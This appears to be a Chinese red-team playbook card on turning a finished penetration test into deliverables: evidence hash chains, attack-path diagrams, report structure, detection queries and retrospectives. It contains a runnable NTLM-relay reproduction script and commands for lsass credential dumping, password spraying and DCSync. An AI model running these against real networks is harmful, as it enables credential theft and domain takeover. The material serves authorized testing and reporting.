# DELIVERY-AND-REPORT — 交付与报告作战卡

**本卡定位**：攻击已经打完（凭据、立足点、域控、目标数据都到手），把「做过的事」变成「客户愿意签字承认、蓝队能自己复核、审计能对上账」的交付物。
**覆盖**：证据保全 5 件套 → 攻击路径图三视图 → 报告四层结构 → 复现脚本与检测验证 → T+ 时间线与复盘 → 三类交付物差异化 → 10 条报废级错误；每节给能直接抄的命令、模板、查询语句、图表源码。
**占位符**：`[RUN]`=演练批次号、`[HOST]`=主机名、`[IP]`=目标地址、`[DOM]`=域名、`[ACCT]`=账号、`[EVID]`=证据编号、`[ATT]`=攻击机、`[OPS]`=操作员。标 `[目标]` 的命令落到受害主机，其余在 `[ATT]` 跑。数据达成证明见 `../exfil-impact/EXFIL-AND-IMPACT.md` §五。

---
## 一、证据保全
### 1.1 什么算证据：五类 + 单件证明力

证据根一次演练一个，进场就建、离场就冻：`00-scope/`（范围、时间窗、白名单、口令保险箱）、`01-evid/`（原始证据，只写一次）、`02-shots/`、`03-timeline/`、`04-paths/`、`05-repro/`、`06-report/`、`07-chain/`（哈希链、SHA256SUMS、TSA 收据、归档包）。

| 证据类型 | 最小采集动作 | 存储形态 | 单件证明力 |
|---|---|---|---|
| 命令输出 | `2>&1 \| tee -a` | `.log` 纯文本 | 中：来源可被质疑，须配头部块 |
| 终端会话 | `script` / `asciinema` | `.log`+`.timing` / `.cast` | 高：带操作时序，证明是交互打出来的 |
| 截图 | `scrot` / PowerShell 全屏 | `.png` + 哈希 | 中：静态图，四要素必须同框 |
| 文件哈希 | `sha256sum` / `Get-FileHash` | `.txt` 清单 | 高：配原件与时间戳后成立 |
| 时间戳 | `date -u` / RFC3161 | `.tsq`+`.tsr` | 高：第三方证明某时刻已存在 |
抓包（`tcpdump -w` → `.pcap`，协议层原始字节）与系统状态快照（注册表导出、`ps`、`systeminfo`，易被后续操作污染，取时带时间）按同一根目录归档。命令原文、输出原文、时间与主机，三类内容必须落盘；省掉任一项，复核环节就变成「你说过」。
### 1.2 格式规范：头部块 + 不加工原则
```text
# ==== EVID-014 ====
# UTC        : 2026-03-11T02:14:07Z
# LOCAL      : 2026-03-11T10:14:07+0800  Asia/Shanghai
# HOST       : fs01.corp.local / 10.10.20.11  (Windows Server 2019 1809 build 17763.4131)
# ACCOUNT    : CORP\svc_backup  (local Administrators)
# OPERATOR   : [OPS]
# CMD        : netexec smb 10.10.20.11 -u svc_backup -p '***' -x 'whoami /priv'
# EVID_PREV  : EVID-013 sha256:1a77c0e5
# ==== OUTPUT (verbatim, no edits) ====
```
| 字段 | 规范 | 反例 |
|---|---|---|
| UTC | RFC3339 秒级 `date -u +%FT%TZ` | `2026/3/11 10:14` |
| LOCAL | 带偏移 `+0800` 并写时区名 | 只写本地时间 |
| HOST | FQDN 与 IP 双写 | 只写 `fs01` |
| ACCOUNT | `域\账号` + 权限档位 | 只写用户名 |
| CMD | 完整原文，口令打 `***`，真值存 `00-scope/secrets.enc` | 改写过的命令 |
| OUTPUT | 报错、乱码、超时、重复行全留 | 删报错只留成功段 |
证据文件里不写解释、不写结论、不删失败尝试。清洗版另存（`col -b < EVID-014.log > EVID-014.clean.log`），原件留原地。
### 1.3 防篡改：封装器 + 哈希链 + 时间戳
```bash
# [ATT] ~/bin/ev —— 用法: ENG=/path/engagements/[RUN] ev EVID-015 fs01 -- netexec smb ...
cat > ~/bin/ev <<'EOF'
#!/usr/bin/env bash
set -uo pipefail; id="$1"; host="$2"; shift 3
f="$(printf '%s/01-evid/%s_%s_T+%04d.log' "$ENG" "$id" "$host" "${T_PLUS:-0}")"
prev=$(tail -1 "$ENG/07-chain/chain.txt" 2>/dev/null | awk '{print $1}')
{ printf '# ==== %s ====\n# UTC: %s\n# LOCAL: %s %s\n# HOST: %s / %s (%s)\n# ACCOUNT: %s@%s (%s)\n' \
    "$id" "$(date -u +%FT%TZ)" "$(TZ=Asia/Shanghai date +%FT%T%z)" "$(TZ=Asia/Shanghai date +%Z)" \
    "$host" "$(getent hosts "$host" | awk '{print $1}')" "$(uname -sr)" "$(whoami)" "$(hostname -s)" "${OPS:-unknown}"
  printf '# CMD: %s\n# EVID_PREV: %s\n# ==== OUTPUT (verbatim, no edits) ====\n' "$*" "${prev:-GENESIS}"
  "$@"; printf '# EXIT: %d\n' "$?"
} 2>&1 | tee -a "$f"
EOF
chmod +x ~/bin/ev
```
```bash
# [ATT] 哈希链：每份与前一份绑定，改任一份即断链，并定位到具体文件
: > 07-chain/chain.txt; prev=GENESIS
while IFS= read -r f; do h=$(sha256sum "$f" | awk '{print $1}')
  printf '%s %s %s\n' "$h" "$prev" "$f" >> 07-chain/chain.txt; prev=$h
done < <(find 01-evid 02-shots -type f | sort); sha256sum 07-chain/chain.txt | tee 07-chain/chain.head
# 校验：逐行重算，报第一处不匹配或断链
awk '{want=$1; prev=$2; f=$3; "sha256sum \"" f "\"" | getline got; close("sha256sum \"" f "\"");
  split(got,a," "); if (a[1]!=want){print "HASH MISMATCH line " NR ": " f; exit 1}
  if (NR>1 && prev!=last){print "CHAIN BROKEN line " NR ": " f; exit 1} last=want}
  END{printf "chain OK: %d files\n", NR}' 07-chain/chain.txt
```
Windows 侧：`Get-ChildItem C:\Temp\evid\*.log | Get-FileHash -Algorithm SHA256 | Export-Csv evid-hashes.csv -NoTypeInformation`；单文件复核 `certutil -hashfile C:\Temp\EVID-014.log SHA256`。
```bash
# [ATT] RFC3161：向 TSA 证明该哈希在某时刻已存在；归档加分离签名，S3 用 --object-lock-mode COMPLIANCE
openssl ts -query -data 07-chain/chain.head -no_nonce -sha256 -cert -out 07-chain/chain.tsq
curl -sS -H 'Content-Type: application/timestamp-query' --data-binary @07-chain/chain.tsq \
     http://timestamp.digicert.com -o 07-chain/chain.tsr
openssl ts -verify -in 07-chain/chain.tsr -queryfile 07-chain/chain.tsq -CAfile tsa-ca.pem
tar --sort=name --mtime='UTC 2026-03-11' --owner=0 --group=0 -cf - 01-evid 02-shots 07-chain \
  | gzip -9 > 07-chain/evid-[RUN].tar.gz && gpg --detach-sign --armor 07-chain/evid-[RUN].tar.gz
chattr +i 01-evid/*.log     # 交付前 chattr -i 解冻
```
### 1.4 截图四要素：缺一项就是废图

四要素 = 任务栏时间 + 主机名 + 终端内容 + 文件路径。给终端标题带上主机名与时间，截全屏而非区域：
```powershell
# [目标] 全屏截图，文件名自带主机名与 UTC
$host.UI.RawUI.WindowTitle = "$env:COMPUTERNAME | $([datetime]::UtcNow.ToString('yyyy-MM-ddTHH:mm:ssZ')) | $env:USERNAME"
Add-Type -AssemblyName System.Windows.Forms,System.Drawing
$b=[System.Windows.Forms.Screen]::PrimaryScreen.Bounds; $bmp=New-Object System.Drawing.Bitmap $b.Width,$b.Height
[System.Drawing.Graphics]::FromImage($bmp).CopyFromScreen($b.Location,[System.Drawing.Point]::Empty,$b.Size)
$out="C:\Temp\shots\EVID-014_$env:COMPUTERNAME`_$([datetime]::UtcNow.ToString('yyyyMMddTHHmmssZ')).png"; $bmp.Save($out)
"$out  $(Get-FileHash $out -Algorithm SHA256 | Select-Object -ExpandProperty Hash)" | Tee-Object -Append C:\Temp\shots.sha256
```
```bash
# [目标] Linux：-d 3 留出摆窗口时间；区域截图只作补充，底稿一律全屏
scrot -d 3 -q 100 "EVID-014_$(hostname -s)_$(date -u +%Y%m%dT%H%M%SZ).png"
DISPLAY=:0 import -window root "EVID-014_$(hostname -s)_$(date -u +%Y%m%dT%H%M%SZ).png"
```
| 要素 | 落地方式 | 拍漏了的补救 |
|---|---|---|
| 任务栏时间 | 全屏含系统托盘，同时日志打一行 `date -u` | 用同名 `.log` 头部 UTC 交叉引用 |
| 主机名 | 终端标题 + 同屏 `hostname`/`hostnamectl` | 补 `ipconfig /all`、`hostname -f` 截图 |
| 终端内容 | 命令原文与输出同画面，不裁报错 | 保留对应 `.log` 并同号引用 |
| 文件路径 | 资源管理器地址栏 / `pwd` 输出 / 桌面图标同屏 | 补 `dir`、`ls -l --full-time` 输出 |
### 1.5 会话录制：三种录法按环境选
```bash
# script：系统自带，-t 写 timing 供回放，-a 追加，-q 静默
script -q -a -t 2>EVID-014.timing EVID-014.log; scriptreplay -t EVID-014.timing EVID-014.log 2
script -q -c "netexec smb [IP] -u [ACCT] -p '***' -x whoami" EVID-015.log
# asciinema：可分享可嵌网页，--idle-time-limit 压掉长空白；cat 抽纯文本给报告引用
asciinema rec "EVID-014_$(hostname -s).cast" -t "EVID-014 [RUN] [HOST]" -c "/bin/bash" --idle-time-limit 2
asciinema cat EVID-014.cast > EVID-014.txt
# tmux pipe-pane：会话已在跑时补录，-o 只在未录制时打开；不带参数 = 停录
: pipe-pane -o -t work 'cat >> ~/evid/#{session_name}-#{window_index}-#{pane_index}.log'; : pipe-pane -t work
```
纪律：开打前 30 秒开录，不是打完补录；一段会话一条记录，超 2 小时切段；`script` 原始流带 ANSI 控制符，原件保留、另出清洗版；`.cast` 与 `.log` 都进哈希链。

---
## 二、攻击路径图
### 2.1 画什么：五段骨架，缺一段就是路径不完整

| 段 | 必须写清 | 证据锚点 |
|---|---|---|
| ① 入口 | 从哪来（外网/内网/供应链/物理）、用什么身份、命中什么 | EVID 编号 + 时间 |
| ② 立足 | 落地主机、落地账号、落地手法（Webshell/凭据/RDP） | 落地文件哈希 |
| ③ 提权 | 从什么权限到什么权限、用了哪个漏洞或配置 | 提权前后 `whoami /priv` |
| ④ 横向 | 跨几台、跨几个网段、用什么协议 | 每跳一条 EVID |
| ⑤ 目标 | 拿到什么（域管/数据/OT 控制），怎么证明 | 达成证明（抽样 + 计数） |
每跳一张节点卡，报告与技术图共用同一套编号：
```text
N03 | 10.10.20.11 fs01.corp.local | Win2019 17763.4131 | CORP\svc_backup | 本地管理员
    | 手法: NTLM relay（Responder + ntlmrelayx -t smb://）| 时间: T+00:42 | 证据: EVID-014 EVID-015
    | 落地物: C:\Windows\Temp\r.exe (sha256 9f2c) | 清场: 已删 (EVID-091)
```
### 2.2 mermaid：源码进库，图随报告走
```mermaid
graph LR
  VPN["vpn01<br/>203.0.113.10<br/>外部入口"]:::entry
  WS["ws-042<br/>10.10.20.42<br/>CORP\\zhang 低权"]:::entry
  FS["fs01<br/>10.10.20.11<br/>本地管理员"]:::mid
  DC["dc01<br/>10.10.30.10<br/>CORP\\Administrator"]:::goal
  DB["erp-db<br/>10.10.30.8:1433<br/>客户表可读"]:::goal
  VPN -->|"① 凭据喷洒<br/>T+00:00 · EVID-001"| WS
  WS -->|"② PrintSpoofer → SYSTEM<br/>T+00:31 · EVID-008"| WS
  WS -->|"③ NTLM relay → SMB<br/>T+00:42 · EVID-014"| FS
  FS -->|"④ DCSync<br/>T+01:05 · EVID-021"| DC
  DC -->|"⑤ 域管直连 SQL<br/>T+01:22 · EVID-027"| DB
  classDef entry fill:#7a1f1f,stroke:#fff,color:#fff
  classDef mid fill:#8a5300,stroke:#fff,color:#fff
  classDef goal fill:#0d5c2c,stroke:#fff,color:#fff
```
```bash
npm i -g @mermaid-js/mermaid-cli
mmdc -i 04-paths/attack.mmd -o 04-paths/attack.svg -b transparent -w 2400
mmdc -i 04-paths/attack.mmd -o 04-paths/attack.png -s 3 -w 2400
```
`-w 2400` 是横向拉伸，跳数多就加宽；进 PDF 用 PNG，进网页用 SVG。draw.io 存未压缩 XML（`File → Properties → 取消 Compressed`）便于 git diff，导出 SVG 勾 `Include a copy of my diagram`，命令行导出 `drawio -x -f svg -o 04-paths/net.svg 04-paths/net.drawio`。
### 2.3 节点信息：图上至少落 5 个字段

| 字段 | 取值示例 | 用途 |
|---|---|---|
| `ip` / `hostname` | 10.10.20.11 / fs01.corp.local | 资产对账 |
| `os` / `build` | Win2019 / 17763.4131 | 解释补丁状态与手法可用性 |
| `account` / `priv` | CORP\svc_backup / 本地管理员 → SYSTEM → 服务账号 → 域用户 → 域管理员 → 域控 | 凭据复用链、权限台阶 |
| `T+` / `tech` / `evid` | T+00:42 / NTLM relay / EVID-014 | 对齐时间线、ATT&CK、证据 |
图只标 IP 不标账号等于没画：读者看不出凭据从哪来、到哪去。
### 2.4 分层三张图

网络层（分段失效点在哪）：
```mermaid
graph TB
  subgraph DMZ["DMZ 10.10.10.0/24"]
    V["vpn01 .5"]
  end
  subgraph OFF["办公 10.10.20.0/24"]
    W["ws-042 .42"]
    F["fs01 .11"]
  end
  subgraph CORE["核心 10.10.30.0/24"]
    D["dc01 .10"]
    E["erp-db .8"]
  end
  V -->|"443 入站放通，RDP 由 VPN 池直通"| W
  W -->|"445/135 全域互通，无主机防火墙"| F
  F -->|"88/389/445 域内扁平"| D
  D -->|"1433 域管直连"| E
```
主机层（落地物、进程、注册表、日志锚点）：
```mermaid
graph LR
  S["services.exe"] --> P["r.exe · PID 4712 · SYSTEM"] --> C["cmd.exe /c whoami /priv"]
  F["C:\\Windows\\Temp\\r.exe<br/>sha256 9f2c · EVID-008"] -.-> P
  R["HKLM\\SYSTEM\\CurrentControlSet\\Services\\evil<br/>ImagePath=r.exe"] -.-> P
  L["4624 Type3 fs01 ← ws-042 · EVID-015"] -.-> P
```
账号层（凭据流向，谁换到谁）：
```mermaid
graph LR
  Z["CORP\\zhang<br/>口令命中"] -->|"VPN 登录"| V["vpn01 会话"]
  V -->|"同口令复用"| W["ws-042 本地会话"]
  M["fs01 机器账号 NT hash"] -->|"relay"| A["fs01 本地管理员"]
  A -->|"SAM dump 4 条"| H["本地 hash 库"] -->|"PtH"| D["dc01"] -->|"DCSync"| K["krbtgt + 域管 hash"]
```

三张图各写一句结论：网络层回答「分段为什么没拦住」，主机层回答「蓝队该在哪布点」，账号层回答「改哪些口令能真正切断」。

---
## 三、报告结构
### 3.0 封面元数据（缺一项，归档环节退回）

`report_id: [RUN]-RPT-v1.3`、`client/classification`（客户全称、商业秘密限项目组）、`scope_ref`（委托文件编号）、`window`（起止 UTC）、`operators`、`version_history`（逐版变更）、`hash`（成品 sha256）。版本记录写清每次改了什么：`1.0 初稿 / 1.3 补 F-07 复测结论`。
### 3.1 执行摘要：三段、六百字，管理层只读这一段
```text
【结论】本次 [RUN] 在 [N] 天窗口内，从外网 [入口类型] 一路达成 [最终权限/最终数据]，确认 [X] 个
独立入口、[Y] 条完整路径，其中 [Z] 条不需要任何初始凭据。环境对「凭据复用 + SMB 未强制签名 +
域内扁平信任」这一组合没有阻断点，换一个入口沿同一路径仍然走得通。整体严重度：[Critical]。
【关键路径】① [入口手法] 拿到 [账号]（T+[mm:ss]）→ ② [提权手法] 到 [权限] → ③ [横向手法] 到
[主机] → ④ [目标]。全链耗时 [hh:mm]，最短路径 [hh:mm]，[X 环节告警，其余无]。
【最紧急三件事】(1) 全域 214 台 Windows 强制 SMB 签名（GPO 一条，7 天，验收：--gen-relay-list 返回
0 行）；(2) 轮换 7 个被复用的服务账号并改策略为 20 位托管密码（14 天，验收：喷洒 30 次零命中）；
(3) 拆办公段与核心段 445/135 互访（30 天，验收：ws 段到 dc 段扫描全 filtered）。
```
| 等级 | 判据（满足任一即成立） | 汇报口径 | 期限 |
|---|---|---|---|
| Critical | 拿到域管/本地 SYSTEM 且触达生产数据；或外部无凭据直达核心 | 决策层，48 小时内 | 7 天 |
| High | 单点横向覆盖 3 台以上；或服务账号 + 共享可读写 | 部门周会 | 30 天 |
| Medium | 需要本地交互、边界内位置、特定业务窗口 | 月度例会 | 90 天 |
| Low | 加固项、配置瑕疵、版本落后 | 报告附录 | 下个变更窗 |
### 3.2 技术细节：一条路径一章，四段固定

| 段 | 内容 | 写法纪律 |
|---|---|---|
| 前置条件 | 需要的凭据、网络位置、目标配置状态 | 写「已具备什么」，不写「假设有什么」 |
| 步骤 | 编号 + 命令原文 + 关键输出行 | 命令可直接粘，输出只留 1-3 行 |
| 证据 | 每步挂 EVID 编号 | 无编号的步骤视为未发生 |
| 根因 | 打到设计层，不停在表象 | 「域内无强制签名且机器账号可 relay」而非「445 开着」 |
根因分层示例：表象 `smb signing disabled` → 配置层「默认域策略没下发」 → 设计层「域内把任意主机当中继，没做 tier 隔离」。写到设计层，整改才有第二、第三个动作。
### 3.3 发现清单：九字段 + 排序规则

| ID | 标题 | 严重度 | 位置 | 手法 | 影响 | 证据 | 修复动作 | 复测方法 |
|---|---|---|---|---|---|---|---|---|
| F-01 | 域管口令可从工作站内存提取 | Critical | ws-042 / 10.10.20.42 | `procdump -ma lsass.exe` + `pypykatz` | 拿到域管 hash，全域可控 | EVID-033 | 启用 Credential Guard、域管禁止登录工作站、krbtgt 轮换两次 | `netexec smb dc01 -u [ACCT] -M lsassy` 返回 0 |
| F-03 | SMB 未强制签名导致 NTLM relay 直取文件服务器 | Critical | fs01 10.10.20.11:445 | Responder + `ntlmrelayx -t smb://` | 任意内网主机可被冒充，共享全读写 | EVID-014/015/016 | GPO 下发 `RequireSecuritySignature=1`，禁用 NTLMv1 | `netexec smb 10.10.20.0/24 --gen-relay-list -` 输出 0 行 |
| F-07 | VPN 门户无速率限制可撞库 | High | vpn01 203.0.113.10 | 47 账号低速喷洒，命中 1 | 外部零成本尝试 | EVID-001/002 | IP + 账号双维度限速、强制 MFA、口令黑名单 | 200 次尝试后 429 且账号锁定 15 分钟 |
排序：先按严重度，同级按「到域控/到数据的剩余跳数」升序，再按修复成本升序。一个发现一条不合并；同一根因多处位置在「位置」列写全，标题点根因。
### 3.4 修复优先级矩阵：影响 × 难度

| 影响 \ 难度 | 低（配置/策略） | 高（架构/改造） |
|---|---|---|
| **高**（可直达域控或数据） | 立即做：7 天，本周变更窗 | 立项做：30 天，给里程碑 + 中间缓解 |
| **低**（需前置条件或多跳） | 批量做：一次变更覆盖全量资产 | 记录并接受：写清残留暴露面与复核周期 |
口径写进附录供客户重算：`优先级 = 影响(1-5) × 可达性(1-3) ÷ 成本(1-5)`；影响 5=域控/生产数据，可达性 3=外部无凭据直达，成本 5=需停机改造。四象限只做分段，避免「全是 P0」。
### 3.5 附录三件套

| 附录 | 内容 | 格式 |
|---|---|---|
| A 工具清单 | 工具 / 版本 / 用途 / 产出证据号 | 表格，版本与 `05-repro/env.yaml` 一致 |
| B 时间线 | T+ 起算全量时间线 | CSV → 报告内嵌表格（见 §5.1） |
| C 原始日志索引 | 文件名 / sha256 前 16 位 / 行数 / 对应发现 | 表格，指向 `01-evid` 与 `07-chain` |
---
## 四、复现与验证
### 4.1 复现脚本：从零到拿权限的最小步骤
```bash
#!/usr/bin/env bash
# 05-repro/F-03_ntlm-relay.sh —— 从零到 fs01 本地管理员
# 用法: DOM=corp.local ACCT=svc_backup PASS='***' ./F-03_ntlm-relay.sh [--dry-run]
set -Eeuo pipefail
: "${DOM:?}" "${ACCT:?}" "${PASS:?}"
FS01="10.10.20.11"; ATT="10.10.10.99"; VICTIM="10.10.20.42"
LOG="repro/F-03-$(date -u +%Y%m%dT%H%M%SZ).log"; DRY=0; [[ "${1:-}" == "--dry-run" ]] && DRY=1
command -v responder >/dev/null && command -v impacket-ntlmrelayx >/dev/null || exit 127
step(){ printf '\n=== [%s] %s\n' "$(date -u +%FT%TZ)" "$*" | tee -a "$LOG"; }
run(){ step "$*"; (( DRY )) && return 0; "$@" 2>&1 | tee -a "$LOG"; return "${PIPESTATUS[0]}"; }
trap 'pkill -f Responder 2>/dev/null || true' EXIT
step "T+00:00 签名状态（只读）"; run netexec smb "$FS01" -u "$ACCT" -p "$PASS" -d "$DOM" --gen-relay-list /tmp/pre.txt
step "T+00:02 Responder 分析模式"; run responder -I eth0 -A -wdv
step "T+00:05 起中继，目标锁 fs01"; run impacket-ntlmrelayx -t "smb://$FS01" -smb2support -socks -of relayed -l /tmp/loot
step "T+00:06 触发认证回调"; run netexec smb "$VICTIM" -u '' -p '' -M coerce_plus -o LISTENER="$ATT"
step "T+00:15 校验是否落成管理员"; run netexec smb "$FS01" -u "$ACCT" -p "$PASS" -d "$DOM" -x 'whoami /priv'
```
| 约定 | 做法 |
|---|---|
| 幂等 + 只读优先 | 重跑不改变系统状态；先 `--gen-relay-list`、`-M` 侦察模块，验证成立后才走写入 |
| 每步可停 | `set -e` 遇错即停，不带半截状态往后走；`timeout 1500` 封顶 |
| 口令不进脚本 | `DOM/ACCT/PASS` 从环境读，`: "${VAR:?}"` 强制非空 |
| 退出码 | 0=复现成立，1=步骤报错，2=环境不满足，127=工具未装 |
| 清理 | `trap` 收尾，落地物与 EVID 编号一起记入清场表 |
### 4.2 环境依赖标注：版本对不上就不算复现
```yaml
# 05-repro/F-03.env.yaml
target: {host: fs01.corp.local, ip: 10.10.20.11, os: "Windows Server 2019 1809", build: "17763.4131",
         patch_level: "2026-01 累积更新", config: {smb_signing: disabled, smb1: disabled, ntlm_min: "NTLMv1 允许"}}
attacker: {os: "Kali 2024.4", ip: 10.10.10.99, tools: {responder: "3.1.4.0", impacket: "0.12.0", netexec: "1.3.0"}}
preconditions: ["攻击机 ↔ fs01 与 ws-042 的 445/tcp 可达", "域内至少 1 台未启用 SMB 签名的主机可被 coercion",
                "已持有任意域用户凭据（触发侧使用）"]
window: "2026-03-11 02:00-06:00 UTC，避开 02:30 备份作业"
limits: {max_duration: "25m", blast_radius: "单台文件服务器只读访问"}
```
```bash
# [ATT] 版本自证，输出贴进 env.yaml 注释
responder --version; impacket-ntlmrelayx -h 2>&1 | head -2; netexec --version
```
```powershell
# [目标] 配置现状，与 env.yaml 对得上才叫复现
Get-SmbServerConfiguration | Select-Object RequireSecuritySignature,EnableSecuritySignature,EnableSMB1Protocol
Get-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Control\Lsa' | Select-Object LmCompatibilityLevel,RestrictSendingNTLMTraffic
systeminfo | findstr /B /C:"OS Name" /C:"OS Version"
```
### 4.3 验证方法：一条发现配三件套

三件套 = 进攻侧复测 + 防守侧查询 + 修复判定阈值。防守方能自己跑，报告可信度从这条起跳。
```spl
index=wineventlog sourcetype=WinEventLog:Security EventCode=4624 Logon_Type=3
| eval acct=mvindex(Account_Name,1)
| stats count values(src_ip) as srcs dc(ComputerName) as hosts by acct
| where hosts > 3 | sort -count
```
```kusto
IdentityLogonEvents
| where Timestamp > ago(7d) and LogonType == "Network" and AuthenticationProtocol =~ "NTLM"
| summarize Attempts=count(), Hosts=dcount(DeviceName) by AccountName, IPAddress
| where Hosts > 3 | order by Attempts desc
```
```yaml
# Sigma：域内 NTLM 网络登录短时集中（relay 前兆）
title: NTLM network logon burst in domain
id: 0b7c3f5e-2d1a-4a63-9e11-8f4c2a6d9b70
logsource: {product: windows, service: security}
detection:
  auth: {EventID: 4624, LogonType: 3, AuthenticationPackageName: NTLM}
  machine: {TargetUserName|endswith: '$'}
  condition: auth and not machine
  timeframe: 15m
level: medium
tags: [attack.t1557.001]
```
```text
# Elastic/ECS： event.code:"4624" and winlog.event_data.LogonType:"3" and winlog.event_data.AuthenticationPackageName:"NTLM"
# Zeek： zeek-cut id.orig_h id.resp_h name action < smb_files.log | sort | uniq -c | sort -rn | head
# Linux： auditctl -a always,exit -F arch=b64 -S execve -k exec_track
#         ausearch -k exec_track -ts recent | aureport -x --summary | sort -k1 -rn | head
# Suricata（单源短时 SMB2 会话突发）：alert smb any any -> $HOME_NET 445 (msg:"SMB2 burst"; flow:established,to_server; \
  content:"|fe|S|M|B"; depth:4; threshold:type both, track by_src, count 20, seconds 60; sid:1000140; rev:1;)
```
| 发现 | 进攻侧复测 | 防守侧查询 | 修复判定 |
|---|---|---|---|
| F-01 lsass 可读 | `netexec smb [HOST] -M lsassy` | 4688 中 `procdump`/`comsvcs.dll` 调用 | 复测 0 条 hash，Credential Guard 为 running |
| F-03 SMB 无签名 | `--gen-relay-list` 出清单 | 4624 Type3 NTLM 短时集中 | `RequireSecuritySignature=True`，清单 0 行 |
| F-07 撞库可行 | `hydra -L users -p [PASS] vpn01 https-post-form` | VPN 网关登录失败按 IP 聚合 | 200 次后 429，账号锁 15 分钟 |
---
## 五、时间线与复盘
### 5.1 时间线格式：T+0 起算

| 列 | 含义 | 示例 |
|---|---|---|
| `T_PLUS` / `EVID` | 相对首条证据的时:分:秒、证据号 | `+00:42:11` / `EVID-014` |
| `UTC` / `LOCAL` | 双时间，LOCAL 带偏移 | `2026-03-11T02:42:11Z` / `2026-03-11T10:42:11+0800` |
| `HOST` / `ACCT` | 动作发生地与该步账号 | `fs01.corp.local` / `CORP\svc_backup` |
| `ACTION` / `RESULT` | 做了什么、结果如何 | `ntlmrelayx -t smb://fs01` / `relay 成功，管理员上下文` |
| `TURNING` | 是否转折点（1/0） | `1` |
```bash
#!/usr/bin/env bash
# 03-timeline/mk-timeline.sh —— 只从证据头部读，禁手改输出
set -Eeuo pipefail; cd "$(dirname "$0")/.."
T0E=$(date -u -d "$(grep -h -m1 '^# UTC' 01-evid/*.log | head -1 | awk '{print $4}')" +%s)
printf 'T_PLUS,UTC,LOCAL,HOST,EVID,ACTION\n'
for f in 01-evid/*.log; do
  utc=$(awk '/^# UTC/{print $4; exit}' "$f"); loc=$(awk '/^# LOCAL/{print $4; exit}' "$f")
  host=$(awk '/^# HOST/{print $4; exit}' "$f"); cmd=$(awk '/^# CMD/{sub(/^# CMD *: /,""); print; exit}' "$f")
  d=$(( $(date -u -d "$utc" +%s) - T0E ))
  printf '+%02d:%02d:%02d,%s,%s,%s,%s,%s\n' $((d/3600)) $((d%3600/60)) $((d%60)) "$utc" "$loc" "$host" "$(basename "$f" .log)" "$cmd"
done | sort -t, -k2,2 > 03-timeline/timeline.csv
```
纪律：时间线只用证据头部时间，事后回忆不进 CSV；每条对应一个 EVID；UTC 与客户时区双列，避免会上对不上日志。
### 5.2 关键时刻：五类转折点，报告里打 ★

| 转折点 | 判据 | 报告位置 |
|---|---|---|
| 入口成立 | 第一次拿到可用凭据 | 执行摘要第 2 段 |
| 提权成立 | 第一次从低权到管理员/SYSTEM | 技术细节第 3 章 |
| 分段失效 | 第一次跨子网成功 | 路径图网络层结论 |
| 目标达成 | 第一次触达目标数据或控制面 | 执行摘要第 1 段 + 达成证明 |
| 蓝队发现 | 防守方首次告警（含告警未响应） | 单列 `T_DETECT`，写「发现到阻断用时」 |
`T_DETECT` 是红队报告的核心指标：全链 90 分钟而告警在 T+95 才出现，结论就一句——检测存在、响应链路为 0。
### 5.3 复盘：三段固定，禁止形容词

| 段 | 每条必须带 | 反例 |
|---|---|---|
| 做对的 | 具体动作 + 为什么有效 + 什么条件下可复用 | 「信息收集做得比较充分」 |
| 做错的 | 现象 + 代价（耗时/暴露次数）+ 根因 | 「时间安排不够合理」 |
| 下次改的 | 动作 + 执行角色 + 验证方式 + 落到哪张卡 | 「加强流程管理」 |
```text
做对的：入口阶段先做 47 账号低速喷洒（1 次/账号/小时）而非全量撞库，告警阈值未被触发，2 小时拿到首个
        凭据。复用条件：目标无 MFA、口令策略宽松。
做错的：横向阶段对 fs01 连续 3 次 relay 失败未看返回码，白耗 26 分钟；根因是没先跑 -A 分析模式确认
        可中继流量，代价是多出 38 条 4625 噪声。
下次改的：所有中继动作前强制跑 responder -A 并落 EVID；执行角色：执行人自检 + 复核人抽查；验证方式：
        05-repro 脚本内置前置检查；落卡：本卡 §4.1，横向手法见 ../credential-lateral/。
```
---
## 六、不同类型的交付
### 6.1 红队演练 / 渗透测试 / 漏洞挖掘：三者结构差异

| 维度 | 红队演练报告 | 渗透测试报告 | 漏洞挖掘报告（SRC/0day） |
|---|---|---|---|
| 目标 | 检验检测与响应能力 | 枚举并验证范围内漏洞 | 证明单个可利用点 |
| 成功判据 | 达成约定目标 + 被发现时长 | 覆盖范围内的漏洞清单与复现 | 最小可复现 PoC |
| 主线章节 | 路径叙事 + 蓝队时间线 + TTP 映射 | 发现清单 + 逐条复现 + 修复动作 | 标题/影响版本/根因/PoC/修复 |
| 发现清单 | 附录级，重点写缺口 | 主体，按严重度排序 | 只要一条，写深 |
| 必含 | 「哪一步会被发现，实际没发现」 | 每条的证据与复测方法 | 受影响版本矩阵与触发条件 |
| 篇幅 / 读者 | 40-80 页 / 决策层 + 蓝队 | 20-50 页 / 运维 + 开发 | 3-10 页 / 厂商响应团队 |
三者共用 §1 的证据规范与 §4 的复现约定，差异只在章节权重：红队报告把「规避检测」写独立一章，渗透测试报告把「修复优先级矩阵」写独立一章，漏洞挖掘报告把「最小 PoC」压到 20 行以内。
### 6.2 三份文档：管理层 / 技术 / 审计

| 文档 | 篇幅 | 只写这些 | 砍掉这些 |
|---|---|---|---|
| 管理层版 | 1-3 页 | 结论、一条关键路径、三件事与期限、投入估算、复测安排 | 命令、IP 清单、CVE 编号、工具版本 |
| 技术版 | 30-60 页 | 全量发现、逐条复现、证据索引、修复动作、检测查询 | 商业话术、组织层面调整 |
| 审计版 | 5-10 页 | 范围文件编号、时间窗、参与人、资产与 IP 清单、触碰的数据类别与处置、证据留存位置与期限、高危动作双人确认记录、离场签字 | 攻击细节、口令、可复用的 payload |
审计版字段：范围依据＝委托文件编号 + 签署日期 + 约定资产条数；时间与人员＝每名操作员起止时间、来源 IP、联系方式；数据处置＝触碰的库表/文件、抽样条数、导出字节数、交付后删除确认（`shred -u -z -n 3` 后 `[ -d ] && echo LEFT || echo CLEAN`，命令与输出进 EVID）；证据留存＝`07-chain` 位置、保存期、链根哈希、TSA 收据编号；异常记录＝非计划重启、业务抖动、误触发告警与恢复时间。
### 6.3 五分钟口头汇报：讲一条路径，讲三件事

| 时间 | 讲什么 | 一句话模板 | 跳过 |
|---|---|---|---|
| 0:00-0:30 | 结论与严重度 | 「从外网一个口令到域管再到客户库，全链 82 分钟，蓝队零告警」 | 背景铺垫 |
| 0:30-1:40 | 一条路径走通 | 「入口 VPN 撞库，第二跳口令复用，第三跳 445 无签名」 | 其余 6 条路径 |
